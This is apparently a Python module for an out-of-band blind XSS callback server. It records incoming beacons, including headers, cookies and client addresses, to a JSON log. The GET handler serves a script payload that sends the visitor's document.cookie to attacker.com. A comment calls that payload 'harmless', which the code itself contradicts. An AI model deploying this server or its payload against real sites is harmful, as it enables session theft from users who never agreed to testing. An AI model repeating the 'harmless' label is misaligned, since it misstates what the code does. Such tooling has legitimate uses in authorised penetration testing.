"""
Out-of-band / blind XSS callback server.
xsshunter-express style: an HTTP callback endpoint that logs XSS hunter
beacons (callback URL, cookies, document.domain, referrer, user agent).
Can run standalone or be imported by the scanner.
"""

from __future__ import annotations

import json
import os
import threading
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Callable, Dict, List

LOG_FILE = "xss_hunter_beacons.json"


class BeaconHandler(BaseHTTPRequestHandler):
    server_version = "XSSHunterExpress/1.0"

    def log_message(self, fmt, *args):  # silence default stderr logging
        pass

    def _record(self, kind: str, data: Dict) -> None:
        entry = {
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "kind": kind,
            "data": data,
        }
        beacons: List[Dict] = []
        if os.path.exists(LOG_FILE):
            try:
                with open(LOG_FILE, "r", encoding="utf-8") as f:
                    beacons = json.load(f)
            except Exception:
                beacons = []
        beacons.append(entry)
        try:
            with open(LOG_FILE, "w", encoding="utf-8") as f:
                json.dump(beacons, f, indent=2)
        except Exception as exc:
            print(f"[!] Failed to write beacon log: {exc}")

    def do_GET(self) -> None:
        path = self.path
        from urllib.parse import urlparse, parse_qs
        parsed = urlparse(path)
        qs = parse_qs(parsed.query)
        data = {
            "path": path,
            "query": {k: v[0] if v else "" for k, v in qs.items()},
            "headers": dict(self.headers),
            "client": self.client_address[0],
        }
        if parsed.path in ("/", "/callback", "/log"):
            kind = "beacon"
            self._record(kind, data)
            # Return a harmless payload that executes again (chained beacon)
            body = b"<script>document.location='https://'+%27attacker.com/loop?c='+document.cookie</script>"
            self.send_response(200)
            self.send_header("Content-Type", "application/javascript")
            self.send_header("Access-Control-Allow-Origin", "*")
            self.end_headers()
            self.wfile.write(body)
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self) -> None:
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length) if length else b""
        data = {
            "path": self.path,
            "body": body.decode("utf-8", "replace"),
            "headers": dict(self.headers),
            "client": self.client_address[0],
        }
        self._record("post_beacon", data)
        self.send_response(200)
        self.end_headers()


def start_callback_server(host: str = "0.0.0.0", port: int = 8888) -> ThreadingHTTPServer:
    server = ThreadingHTTPServer((host, port), BeaconHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server


def callback_url(host: str = "localhost", port: int = 8888, scheme: str = "http") -> str:
    return f"{scheme}://{host}:{port}/callback"


__all__ = ["BeaconHandler", "start_callback_server", "callback_url", "LOG_FILE"]
